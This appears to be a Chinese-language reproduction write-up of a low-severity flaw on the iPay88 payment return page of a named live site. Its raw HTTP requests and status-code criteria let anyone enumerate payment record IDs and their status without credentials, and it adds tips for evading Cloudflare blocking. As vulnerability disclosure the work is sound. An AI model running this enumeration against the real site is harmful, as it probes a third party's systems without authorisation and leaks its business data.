# iPay88 返回页 remittance_id 状态 oracle（复现文档）

## 前置
- 目标存在 iPay88 支付通道，返回/回调落地页形如 `/ipay88/return`。
- 零凭据：无 Cookie、无 Authorization、无签名、无 Referer 要求。
- 执行机若挂代理会改写响应，必须 `curl --noproxy '*'`；目标前置 Cloudflare，串行 ≥1s、带浏览器 UA。

## 请求与响应

### 1) 已支付记录
```
GET /ipay88/return?remittance_id=99999 HTTP/2
Host: pay.seagm.com
User-Agent: <browser UA>
Accept: */*
```
```
HTTP/2 302
location: https://pay.seagm.com/seagm/success?remittance_id=99999&flag=online&msg=Payment+Completed.
```

### 2) 处理中记录
```
GET /ipay88/return?remittance_id=1000 HTTP/2
Host: pay.seagm.com
```
```
HTTP/2 302
location: https://pay.seagm.com/seagm/process?...msg=Payment+processing.
```

### 3) 不存在的记录（枚举基线）
```
GET /ipay88/return?remittance_id=123457 HTTP/2
Host: pay.seagm.com
```
```
HTTP/2 500
Page is temporarily unavailable
```

### 4) 阴性对照：附加入参不改变结果
```
GET /ipay88/return?remittance_id=123456&Status=1&Amount=100&Currency=USD HTTP/2
Host: pay.seagm.com
```
→ 302，跳转与只传 remittance_id 时一致，未出现新的状态变化。

### 5) 关联入口回显参数
```
GET /failed?remittance_id=1 HTTP/2
Host: pay.seagm.com
```
→ `302 /error?trade_id=0&msg=Invalid+msg&remittance_id=1&from=failed`（入参原样拼进 Location，仅回显，无额外数据）。

## 判据
| 观测 | 含义 |
|---|---|
| 302 → `/seagm/success`，msg=Payment Completed | 记录存在且支付完成 |
| 302 → `/seagm/process`，msg=Payment processing | 记录存在且处理中 |
| 500 异常页 | 记录不存在 |
| 403 / CF 挑战 | 被 WAF 拦，不算阴性 |

连续 5 轮重复同一组 id（99999/50000/123457）结果完全稳定，可排除抖动。

## 影响与边界
- 可匿名顺序枚举 remittance_id，得到全站支付单的存在性与状态分布（业务规模/转化率侧信道）。
- 未取得金额、卡信息、商户号；未观察到通过该入口改写支付状态（附加 Status/Amount 无效），因此按 Low 记。
- 不要对真实交易尝试改状态；只做只读探测。

## 失败常见原因
- 走代理/透明代理导致状态码与 Location 被改写 → 假阳/假阴。
- 不带 UA 或突发高频 → Cloudflare 403，被误判成「记录不存在」。
- 只发一次就看 500 → 抖动误判，应 ≥3 轮。